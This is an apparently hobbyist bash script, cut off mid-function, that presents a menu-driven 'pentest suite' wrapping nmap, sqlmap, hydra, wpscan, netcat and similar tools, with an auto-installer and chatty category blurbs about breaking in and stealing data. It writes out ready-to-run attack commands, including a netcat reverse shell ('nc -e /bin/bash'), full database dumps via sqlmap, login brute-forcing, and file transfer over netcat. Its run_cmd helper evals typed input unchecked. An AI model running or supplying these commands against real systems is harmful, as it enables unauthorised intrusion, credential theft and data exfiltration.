#!/bin/bash
# ============================================================
#  100 TOOLS - CYBERSECURITY PENTEST SUITE
#  Type m + number to jump anywhere
#  Examples: m1, m11, m46, m100
#  Auto-installs missing tools on first run.
# ============================================================

VERSION="1.0"
BOLD='\033[1m'
RED='\033[0;31m'
GREEN='\033[0;32m'
CYAN='\033[0;36m'
YELLOW='\033[1;33m'
NC='\033[0m'

# ==============================================================
#  AUTO-INSTALLER - checks ALL critical tools
# ==============================================================
check_and_install_tools() {
    local required_tools="nmap nc nikto sqlmap hydra tshark gobuster ffuf aircrack-ng masscan dnsrecon whois sslscan dirb wfuzz wafw00f hashcat john cewl crunch wifite reaver bully bettercap apktool adb steghide foremost rustscan nuclei subfinder wpscan chisel"

    local missing=""
    for tool in $required_tools; do
        if ! command -v $tool &>/dev/null; then
            missing="$missing $tool"
        fi
    done

    if [ -z "$missing" ]; then
        return 0
    fi

    clear
    echo -e "${CYAN}${BOLD}"
    echo "==============================================="
    echo "       FIRST RUN - INSTALLING ALL TOOLS"
    echo "==============================================="
    echo -e "${NC}"
    echo ""
    echo -e "${YELLOW}Missing tools:$missing${NC}"
    echo ""
    echo -e "${YELLOW}We need to download them.${NC}"
    echo -e "${YELLOW}This will take a few minutes.${NC}"
    echo ""
    echo -n "Proceed with installation? (y/n): "
    read ans

    if [ "$ans" != "y" ] && [ "$ans" != "Y" ]; then
        echo ""
        echo "Some tools may not work until installed."
        echo -n "Press enter to continue... "
        read
        return 0
    fi

    echo ""
    echo -e "${GREEN}Updating package lists...${NC}"
    sudo apt update -qq 2>/dev/null

    echo -e "${GREEN}Installing apt packages...${NC}"
    echo ""

    # Install from apt - skip theHarvester and exploitdb if not found
    for pkg in nmap netcat-openbsd nikto sqlmap hydra tshark gobuster ffuf aircrack-ng masscan dnsrecon whois sslscan dirb wfuzz wafw00f socat hashcat john cewl crunch wifite reaver bully bettercap apktool adb steghide foremost; do
        sudo apt install -y $pkg 2>/dev/null || echo "Note: $pkg not in repo, trying alternative..."
    done

    # theHarvester - try apt first, then pip
    if ! command -v theharvester &>/dev/null; then
        echo "Installing theHarvester..."
        sudo apt install -y theharvester 2>/dev/null || pip3 install theHarvester 2>/dev/null
    fi

    # exploitdb / searchsploit
    if ! command -v searchsploit &>/dev/null; then
        echo "Installing exploitdb..."
        sudo apt install -y exploitdb 2>/dev/null
        if ! command -v searchsploit &>/dev/null; then
            sudo git clone https://github.com/offensive-security/exploitdb.git /opt/exploitdb 2>/dev/null
            sudo ln -sf /opt/exploitdb/searchsploit /usr/local/bin/searchsploit 2>/dev/null
        fi
    fi

    # rustscan
    if ! command -v rustscan &>/dev/null; then
        echo "Installing rustscan..."
        wget -q https://github.com/RustScan/RustScan/releases/download/2.1.1/rustscan_2.1.1_amd64.deb -O /tmp/rustscan.deb 2>/dev/null
        sudo dpkg -i /tmp/rustscan.deb 2>/dev/null; sudo apt install -f -y 2>/dev/null
        rm -f /tmp/rustscan.deb
    fi

    # nuclei
    if ! command -v nuclei &>/dev/null; then
        echo "Installing nuclei..."
        go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest 2>/dev/null
        sudo cp ~/go/bin/nuclei /usr/local/bin/ 2>/dev/null
    fi

    # subfinder
    if ! command -v subfinder &>/dev/null; then
        echo "Installing subfinder..."
        go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest 2>/dev/null
        sudo cp ~/go/bin/subfinder /usr/local/bin/ 2>/dev/null
    fi

    # wpscan
    if ! command -v wpscan &>/dev/null; then
        echo "Installing wpscan..."
        sudo gem install wpscan 2>/dev/null
    fi

    # chisel
    if ! command -v chisel &>/dev/null; then
        echo "Installing chisel..."
        wget -q https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz -O /tmp/chisel.gz 2>/dev/null
        gunzip -f /tmp/chisel.gz 2>/dev/null; chmod +x /tmp/chisel 2>/dev/null
        sudo mv /tmp/chisel /usr/local/bin/chisel 2>/dev/null
    fi

    # nuclei templates
    if [ ! -d ~/nuclei-templates ]; then
        echo "Downloading nuclei templates..."
        git clone https://github.com/projectdiscovery/nuclei-templates.git ~/nuclei-templates 2>/dev/null &
    fi

    echo ""
    echo -e "${GREEN}Installation complete!${NC}"
    echo ""
    echo -n "Press enter to continue... "
    read
}

banner() {
    clear
    echo -e "${CYAN}${BOLD}"
    echo "==============================================="
    echo "      100 TOOLS MANAGER - PENTEST SUITE"
    echo "                  $VERSION"
    echo ""
    echo "  Type m+NUMBER to jump anywhere"
    echo "  Example: m1=Recon  m11=nmap  m100=foremost"
    echo "==============================================="
    echo -e "${NC}"
}

pause() {
    echo ""
    echo -n "Press enter to go back... "
    read
}

get_target() {
    echo -n "Enter target IP, hostname, URL, or range: "
    read target
}

get_target_http() {
    echo -n "Enter target URL (example: http://example.com): "
    read target
}

run_cmd() {
    echo ""
    echo "-----------------------------------------------"
    echo -e "  ${GREEN}$1${NC}"
    echo "-----------------------------------------------"
    eval "$1"
    echo "-----------------------------------------------"
    pause
}

detect_lan() {
    default_iface=$(ip route | grep default | awk '{print $5}' | head -n1)
    [ -n "$default_iface" ] && ip -o -f inet addr show "$default_iface" 2>/dev/null | awk '{print $4}' | head -n1
}

# ==============================================================
#  MAIN MENU
# ==============================================================
main_menu() {
    while true; do
        banner
        echo -e "${BOLD}MAIN MENU${NC}"
        echo "Pick a category. Or type m + NUMBER to jump."
        echo "Example: m1  m11  m46  m100"
        echo ""
        echo "  1 - RECON and INFO GATHERING       tools 01-15"
        echo "  2 - VULNERABILITY ANALYSIS         tools 16-30"
        echo "  3 - WEB APPLICATION TESTING        tools 31-45"
        echo "  4 - EXPLOITATION and DELIVERY      tools 46-60"
        echo "  5 - POST-EXPLOITATION and PRIVESC  tools 61-70"
        echo "  6 - PASSWORD ATTACKS               tools 71-80"
        echo "  7 - WIRELESS and BLUETOOTH         tools 81-87"
        echo "  8 - MOBILE and IOT TESTING         tools 88-93"
        echo "  9 - CLOUD and API TESTING          tools 94-97"
        echo "  10 - FORENSICS and STEGANOGRAPHY   tools 98-100"
        echo ""
        echo "  --------------------------------"
        echo "  Q - Quit"
        echo ""
        echo -n "Choose: "
        read choice

        if echo "$choice" | grep -qi '^m[0-9]'; then
            num=$(echo "$choice" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi

        case $choice in
            1)  cat_recon ;;
            2)  cat_vuln ;;
            3)  cat_web ;;
            4)  cat_exploit ;;
            5)  cat_post ;;
            6)  cat_password ;;
            7)  cat_wireless ;;
            8)  cat_mobile ;;
            9)  cat_cloud ;;
            10) cat_forensics ;;
            q|Q|quit|exit) exit 0 ;;
            *) main_menu ;;
        esac
    done
}

route_jump() {
    local num=$1
    case $num in
        1)  cat_recon ;;
        2)  cat_vuln ;;
        3)  cat_web ;;
        4)  cat_exploit ;;
        5)  cat_post ;;
        6)  cat_password ;;
        7)  cat_wireless ;;
        8)  cat_mobile ;;
        9)  cat_cloud ;;
        10) cat_forensics ;;
        11) tool_nmap ;;
        12) tool_netcat ;;
        13) tool_masscan ;;
        14) tool_rustscan ;;
        15) echo "dnsrecon - not wired yet." ; pause ;;
        16) tool_nikto ;;
        17) tool_nuclei ;;
        18) tool_wpscan ;;
        23) tool_testssl ;;
        24) tool_sslscan ;;
        31) tool_sqlmap ;;
        32) tool_gobuster ;;
        33) tool_ffuf ;;
        34) tool_dirb ;;
        36) tool_wfuzz ;;
        39) tool_commix ;;
        43) tool_wafw00f ;;
        46) tool_metasploit ;;
        47) tool_msfvenom ;;
        48) tool_searchsploit ;;
        50) tool_evilwinrm ;;
        53) tool_chisel ;;
        54) tool_socat ;;
        71) tool_hydra ;;
        72) tool_hashcat ;;
        73) tool_john ;;
        77) tool_cewl ;;
        78) tool_crunch ;;
        81) tool_aircrack ;;
        82) tool_wifite ;;
        83) tool_reaver ;;
        86) tool_bettercap ;;
        92) tool_adb ;;
        96) tool_trivy ;;
        98) tool_steghide ;;
        100) tool_foremost ;;
        *)
            if [ "$num" -ge 1 ] && [ "$num" -le 100 ]; then
                echo "Tool $num - not wired yet. Send the tool name and I will wire it up."
                pause
            else
                echo "Unknown jump: m$num"
                pause
            fi
            ;;
    esac
}

# ==============================================================
#  CATEGORY MENUS
# ==============================================================

cat_recon() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}RECON and INFO GATHERING (tools 01-15)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "Before you hack anything, you gotta FIND stuff."
        echo "Recon means looking around to see what is alive,"
        echo "what ports are open, what websites exist,"
        echo "what names the target uses. Like a spy"
        echo "watching a building before breaking in."
        echo ""
        echo "These tools scan networks, look up domains,"
        echo "find subdomains, and map everything out."
        echo "==========================================="
        echo ""
        echo "m11  nmap       - Scan network and ports"
        echo "m12  netcat     - Port scan and shells"
        echo "m13  masscan    - Super fast port scanner"
        echo "m14  rustscan   - Fastest scanner in Rust"
        echo "m15  dnsrecon   - DNS info gathering"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_recon ;;
        esac
    done
}

cat_vuln() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}VULNERABILITY ANALYSIS (tools 16-30)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "Now you found a target. Is it weak?"
        echo "Vuln analysis means checking if the stuff"
        echo "you found has known security holes."
        echo ""
        echo "Like checking if a door has a broken lock."
        echo "These tools scan websites, servers, and"
        echo "apps for known bugs and outdated software."
        echo "==========================================="
        echo ""
        echo "m16  nikto      - Scan web servers"
        echo "m17  nuclei     - Scan with templates"
        echo "m18  wpscan     - Scan WordPress sites"
        echo "m23  testssl    - Check SSL certs"
        echo "m24  sslscan    - SSL scanner"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_vuln ;;
        esac
    done
}

cat_web() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}WEB APPLICATION TESTING (tools 31-45)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "Websites and web apps are the most common"
        echo "thing you will hack. This is all about"
        echo "finding holes in websites."
        echo ""
        echo "SQL injection, XSS, directory busting,"
        echo "command injection - if a website has a"
        echo "weakness, these tools find it."
        echo "==========================================="
        echo ""
        echo "m31  sqlmap     - SQL injection"
        echo "m32  gobuster   - Find hidden pages"
        echo "m33  ffuf       - Web fuzzing"
        echo "m34  dirb       - Find directories"
        echo "m36  wfuzz      - Web fuzzer"
        echo "m39  commix     - Command injection"
        echo "m43  wafw00f    - Detect WAF firewall"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_web ;;
        esac
    done
}

cat_exploit() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}EXPLOITATION and DELIVERY (tools 46-60)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "You found a hole. Now what? Exploitation"
        echo "means actually USING that hole to get in."
        echo ""
        echo "This is where you send payloads, run"
        echo "exploits, get reverse shells, and take"
        echo "control of the target machine."
        echo "==========================================="
        echo ""
        echo "m46  metasploit  - All-in-one exploit tool"
        echo "m47  msfvenom    - Make payloads"
        echo "m48  searchsploit - Find exploits"
        echo "m50  evil-winrm  - Windows remote shell"
        echo "m53  chisel      - Make tunnels"
        echo "m54  socat       - Connect things together"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_exploit ;;
        esac
    done
}

cat_post() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}POST-EXPLOITATION and PRIVESC (tools 61-70)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "You are inside the system. Now what?"
        echo "Post-exploit means grabbing passwords,"
        echo "stealing data, and getting MORE access."
        echo ""
        echo "Privilege escalation means going from a"
        echo "regular user to ADMIN or ROOT. These tools"
        echo "find ways to upgrade your power."
        echo "==========================================="
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_post ;;
        esac
    done
}

cat_password() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}PASSWORD ATTACKS (tools 71-80)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "Passwords are the keys to the kingdom."
        echo "These tools help you CRACK or BRUTE FORCE"
        echo "passwords."
        echo ""
        echo "Brute force means try lots of passwords fast."
        echo "Password cracking means turn a hash back"
        echo "into the real password."
        echo "==========================================="
        echo ""
        echo "m71  hydra      - Brute force SSH, FTP, etc"
        echo "m72  hashcat    - Crack hashes fast"
        echo "m73  john       - John the Ripper"
        echo "m77  cewl       - Make wordlist from site"
        echo "m78  crunch     - Make custom wordlist"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_password ;;
        esac
    done
}

cat_wireless() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}WIRELESS and BLUETOOTH (tools 81-87)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "WiFi networks and Bluetooth devices -"
        echo "anything that sends signals through the air."
        echo ""
        echo "These tools crack WiFi passwords, find"
        echo "hidden networks, capture handshakes."
        echo "==========================================="
        echo ""
        echo "m81  aircrack-ng  - Crack WiFi passwords"
        echo "m82  wifite       - Auto WiFi hacking"
        echo "m83  reaver       - Crack WPS PIN"
        echo "m86  bettercap    - Sniff and spoof"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_wireless ;;
        esac
    done
}

cat_mobile() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}MOBILE and IOT TESTING (tools 88-93)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "Phones, smart TVs, cameras, routers -"
        echo "anything that is not a normal computer."
        echo ""
        echo "These tools break open Android apps,"
        echo "analyze phone security, and look inside"
        echo "firmware of IoT devices."
        echo "==========================================="
        echo ""
        echo "m92  adb        - Android debug commands"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_mobile ;;
        esac
    done
}

cat_cloud() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}CLOUD and API TESTING (tools 94-97)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "AWS, Google Cloud, Azure - companies"
        echo "store their stuff in the cloud now."
        echo ""
        echo "These tools check if the cloud setup is"
        echo "safe and scan containers for bugs."
        echo "==========================================="
        echo ""
        echo "m96  trivy       - Scan containers for bugs"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_cloud ;;
        esac
    done
}

cat_forensics() {
    while true; do
        banner
        echo -e "${YELLOW}${BOLD}FORENSICS and STEGANOGRAPHY (tools 98-100)${NC}"
        echo "==========================================="
        echo "WHAT THIS IS:"
        echo "Forensics means looking at what happened"
        echo "AFTER a hack. Finding deleted files."
        echo ""
        echo "Steganography means hiding secrets inside"
        echo "pictures, music, or videos."
        echo "==========================================="
        echo ""
        echo "m98  steghide   - Hide data in images"
        echo "m100 foremost   - Recover deleted files"
        echo ""
        echo "B - Back to main menu"
        echo ""
        echo -n "Type m+NUMBER or B: "
        read c
        if echo "$c" | grep -qi '^m[0-9]'; then
            num=$(echo "$c" | sed 's/^[Mm]//')
            route_jump "$num"
            continue
        fi
        case $(echo "$c" | tr '[:upper:]' '[:lower:]') in
            b|back) return ;;
            *) cat_forensics ;;
        esac
    done
}

# ==============================================================
#  TOOL FUNCTIONS
# ==============================================================
tool_nmap() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 11/100: NMAP - Network Mapper${NC}"
        echo ""
        echo " 1 - Ping sweep - find live hosts"
        echo " 2 - Fast scan - top 1000 ports"
        echo " 3 - Full scan - all 65535 ports"
        echo " 4 - Service and version detection"
        echo " 5 - OS fingerprinting"
        echo " 6 - Vulnerability scan"
        echo " 7 - Aggressive scan"
        echo " 8 - Default NSE scripts"
        echo " 9 - HTTP enum scan"
        echo "10 - UDP scan"
        echo "11 - Firewall detection"
        echo "12 - Custom nmap command"
        echo "13 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1)
                cidr=$(detect_lan)
                if [ -n "$cidr" ]; then
                    echo "Detected network: $cidr"
                    echo -n "Use this? (y/n): "
                    read ans
                    [ "$ans" = "y" ] && target="$cidr" || get_target
                else
                    get_target
                fi
                run_cmd "sudo nmap -sn -T4 -n --reason $target"
                ;;
            2)  get_target; run_cmd "sudo nmap -sS -sV -T4 --top-ports 1000 -n $target" ;;
            3)  get_target; run_cmd "sudo nmap -sS -sV -T4 -p- -n --max-retries 1 $target" ;;
            4)  get_target; run_cmd "sudo nmap -sS -sV --version-intensity 9 -T4 -n $target" ;;
            5)  get_target; run_cmd "sudo nmap -O -T4 -n --osscan-guess $target" ;;
            6)  get_target; run_cmd "sudo nmap -sS -sV -T4 -n --script=vuln $target" ;;
            7)  get_target; run_cmd "sudo nmap -A -T4 -n $target" ;;
            8)  get_target; run_cmd "sudo nmap -sS -sC -T4 -n $target" ;;
            9)  get_target_http; run_cmd "nmap -sV -T4 -n --script=http-enum,http-title,http-server-header,http-headers $target" ;;
            10) get_target; run_cmd "sudo nmap -sU -T4 -n --top-ports 100 $target" ;;
            11) get_target; run_cmd "sudo nmap -sA -T4 -n $target" ;;
            12) get_target; echo -n "Flags: "; read flags; run_cmd "sudo nmap $flags $target" ;;
            13) return ;;
            *) tool_nmap ;;
        esac
    done
}

tool_netcat() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 12/100: NETCAT - Swiss Army Knife${NC}"
        echo ""
        echo " 1 - Port scan 1-1024"
        echo " 2 - Banner grab"
        echo " 3 - Listen for connection"
        echo " 4 - Send file"
        echo " 5 - Receive file"
        echo " 6 - Reverse shell listener"
        echo " 7 - Reverse shell payload"
        echo " 8 - Chat between machines"
        echo " 9 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target; echo -n "Port range (e.g. 1-1024): "; read ports; run_cmd "nc -zv $target $ports 2>&1 | grep -v refused" ;;
            2) get_target; echo -n "Port: "; read port; run_cmd "echo '' | nc -w 3 $target $port" ;;
            3) echo -n "Port: "; read port; run_cmd "nc -lvnp $port" ;;
            4) echo -n "Target IP: "; read t2; echo -n "Port: "; read port; echo -n "File: "; read f; run_cmd "nc -w 3 $t2 $port < $f" ;;
            5) echo -n "Port: "; read port; echo -n "Output file: "; read f; run_cmd "nc -lvnp $port > $f" ;;
            6) echo -n "Port: "; read port; run_cmd "nc -lvnp $port" ;;
            7) echo -n "Your IP: "; read lip; echo -n "Port: "; read port; run_cmd "nc -e /bin/bash $lip $port" ;;
            8) echo -n "1) Host 2) Connect: "; read m; echo -n "Port: "; read port; [ "$m" = "1" ] && run_cmd "nc -lvnp $port" || (echo -n "Host IP: "; read hip; run_cmd "nc $hip $port") ;;
            9) return ;;
            *) tool_netcat ;;
        esac
    done
}

tool_masscan() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 13/100: MASSCAN - Super Fast Port Scanner${NC}"
        echo ""
        echo " 1 - Quick scan - top 100 ports"
        echo " 2 - Full scan - all 65535 ports"
        echo " 3 - Scan specific ports"
        echo " 4 - Scan with service detection"
        echo " 5 - Custom command"
        echo " 6 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target; run_cmd "sudo masscan $target --top-ports 100 --rate=1000" ;;
            2) get_target; run_cmd "sudo masscan $target -p0-65535 --rate=1000" ;;
            3) get_target; echo -n "Ports (e.g. 22,80,443): "; read p; run_cmd "sudo masscan $target -p$p --rate=1000" ;;
            4) get_target; run_cmd "sudo masscan $target --top-ports 100 --rate=1000 --banners" ;;
            5) get_target; echo -n "Flags: "; read f; run_cmd "sudo masscan $target $f" ;;
            6) return ;;
            *) tool_masscan ;;
        esac
    done
}

tool_rustscan() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 14/100: RUSTSCAN - Fastest Port Scanner${NC}"
        echo ""
        echo " 1 - Quick scan - common ports"
        echo " 2 - Full scan with nmap service detect"
        echo " 3 - Scan specific ports"
        echo " 4 - Custom command"
        echo " 5 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target; run_cmd "rustscan -a $target -- -sV" ;;
            2) get_target; run_cmd "rustscan -a $target -- -sV -sC" ;;
            3) get_target; echo -n "Ports: "; read p; run_cmd "rustscan -a $target -p $p -- -sV" ;;
            4) get_target; echo -n "Flags: "; read f; run_cmd "rustscan -a $target $f" ;;
            5) return ;;
            *) tool_rustscan ;;
        esac
    done
}

tool_nikto() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 16/100: NIKTO - Web Server Scanner${NC}"
        echo ""
        echo " 1 - Basic scan HTTP"
        echo " 2 - SSL/HTTPS scan"
        echo " 3 - Scan on specific port"
        echo " 4 - Save HTML report"
        echo " 5 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; run_cmd "nikto -h $target" ;;
            2) get_target_http; run_cmd "nikto -h $target -ssl" ;;
            3) get_target_http; echo -n "Port: "; read p; run_cmd "nikto -h $target -p $p" ;;
            4) get_target_http; run_cmd "nikto -h $target -o /tmp/nikto_report.html -Format html" ;;
            5) return ;;
            *) tool_nikto ;;
        esac
    done
}

tool_nuclei() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 17/100: NUCLEI - Template Vuln Scanner${NC}"
        echo ""
        echo " 1 - Basic scan"
        echo " 2 - Scan with severity filter"
        echo " 3 - Scan specific category"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; run_cmd "nuclei -u $target" ;;
            2) get_target_http; echo -n "Severity (critical,high,medium,low): "; read s; run_cmd "nuclei -u $target -severity $s" ;;
            3) get_target_http; echo -n "Category (cves, exposures, misconfig): "; read cat; run_cmd "nuclei -u $target -t ~/nuclei-templates/$cat/" ;;
            4) return ;;
            *) tool_nuclei ;;
        esac
    done
}

tool_wpscan() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 18/100: WPScan - WordPress Scanner${NC}"
        echo ""
        echo " 1 - Basic scan"
        echo " 2 - Enumerate users"
        echo " 3 - Brute force login"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; run_cmd "wpscan --url $target" ;;
            2) get_target_http; run_cmd "wpscan --url $target --enumerate u" ;;
            3) get_target_http; echo -n "User: "; read u; echo -n "Wordlist: "; read w; run_cmd "wpscan --url $target --usernames $u --passwords $w" ;;
            4) return ;;
            *) tool_wpscan ;;
        esac
    done
}

tool_testssl() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 23/100: testssl - SSL/TLS Checker${NC}"
        echo ""
        echo " 1 - Check SSL on a website"
        echo " 2 - Quick check vulnerabilities"
        echo " 3 - Full check with all tests"
        echo " 4 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; run_cmd "testssl $target" ;;
            2) get_target_http; run_cmd "testssl --vulnerable $target" ;;
            3) get_target_http; run_cmd "testssl --full $target" ;;
            4) return ;;
            *) tool_testssl ;;
        esac
    done
}

tool_sslscan() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 24/100: sslscan - SSL Scanner${NC}"
        echo ""
        echo " 1 - Scan SSL/TLS on a host"
        echo " 2 - Scan on specific port"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target; run_cmd "sslscan $target" ;;
            2) get_target; echo -n "Port: "; read p; run_cmd "sslscan $target:$p" ;;
            3) return ;;
            *) tool_sslscan ;;
        esac
    done
}

tool_sqlmap() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 31/100: SQLMAP - SQL Injection${NC}"
        echo ""
        echo " 1 - Basic GET param injection"
        echo " 2 - POST form injection"
        echo " 3 - Cookie injection"
        echo " 4 - Enumerate tables"
        echo " 5 - Dump database"
        echo " 6 - Smart and batch fast mode"
        echo " 7 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "URL: "; read url; run_cmd "sqlmap -u '$url' --batch" ;;
            2) echo -n "URL: "; read url; echo -n "POST data: "; read d; run_cmd "sqlmap -u '$url' --data='$d' --batch" ;;
            3) echo -n "URL: "; read url; echo -n "Cookie: "; read ck; run_cmd "sqlmap -u '$url' --cookie='$ck' --batch" ;;
            4) echo -n "URL: "; read url; run_cmd "sqlmap -u '$url' --batch --tables" ;;
            5) echo -n "URL: "; read url; echo -n "DB name or blank for all: "; read db; [ -n "$db" ] && f="-D $db" || f=""; run_cmd "sqlmap -u '$url' --batch $f --dump-all --threads 2" ;;
            6) echo -n "URL: "; read url; run_cmd "sqlmap -u '$url' --batch --smart --level 3 --risk 2" ;;
            7) return ;;
            *) tool_sqlmap ;;
        esac
    done
}

tool_gobuster() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 32/100: GOBUSTER - Directory and DNS${NC}"
        echo ""
        echo " 1 - Dir busting with common wordlist"
        echo " 2 - Dir busting with medium wordlist"
        echo " 3 - Dir busting with extensions"
        echo " 4 - Subdomain enumeration"
        echo " 5 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; run_cmd "gobuster dir -u $target -w /usr/share/wordlists/dirb/common.txt -t 50" ;;
            2) get_target_http; run_cmd "gobuster dir -u $target -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50" ;;
            3) get_target_http; echo -n "Extensions (e.g. php,txt,html): "; read e; run_cmd "gobuster dir -u $target -w /usr/share/wordlists/dirb/common.txt -x $e -t 50" ;;
            4) echo -n "Domain: "; read d; run_cmd "gobuster dns -d $d -w /usr/share/wordlists/amass/subdomains-top1mil-20000.txt -t 50" ;;
            5) return ;;
            *) tool_gobuster ;;
        esac
    done
}

tool_ffuf() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 33/100: FFUF - Web Fuzzing${NC}"
        echo ""
        echo " 1 - Directory fuzzing"
        echo " 2 - Parameter fuzzing GET"
        echo " 3 - Subdomain fuzzing"
        echo " 4 - Custom ffuf command"
        echo " 5 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) echo -n "URL with FUZZ (e.g. http://site.com/FUZZ): "; read url; run_cmd "ffuf -u '$url' -w /usr/share/wordlists/dirb/common.txt -t 80 -c" ;;
            2) echo -n "URL with FUZZ (e.g. http://site.com/page?param=FUZZ): "; read url; run_cmd "ffuf -u '$url' -w /usr/share/seclists/Fuzzing/special-chars.txt -t 80 -c" ;;
            3) echo -n "Domain with FUZZ (e.g. http://FUZZ.example.com): "; read url; run_cmd "ffuf -u '$url' -w /usr/share/wordlists/amass/subdomains-top1mil-20000.txt -t 80 -c" ;;
            4) echo -n "Full ffuf command: "; read cmd; run_cmd "ffuf $cmd" ;;
            5) return ;;
            *) tool_ffuf ;;
        esac
    done
}

tool_dirb() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 34/100: DIRB - Directory Brute Force${NC}"
        echo ""
        echo " 1 - Basic directory scan"
        echo " 2 - Scan with file extensions"
        echo " 3 - Back"
        echo ""
        echo -n "Choose: "
        read c
        case $c in
            1) get_target_http; run_cmd "dirb $target /usr/share/wordlists/dirb/common.txt" ;;
            2) get_target_http; echo -n "Extensions (e.g. .php,.txt): "; read e; run_cmd "dirb $target /usr/share/wordlists/dirb/common.txt -X $e" ;;
            3) return ;;
            *) tool_dirb ;;
        esac
    done
}

tool_wfuzz() {
    while true; do
        banner
        echo -e "${BOLD}TOOL 36/100: WFUZZ - Web Fuzzer${NC}"
        echo ""
        echo " 1 - Directory fuzzing"
        echo " 2 - Parameter fuzzing"
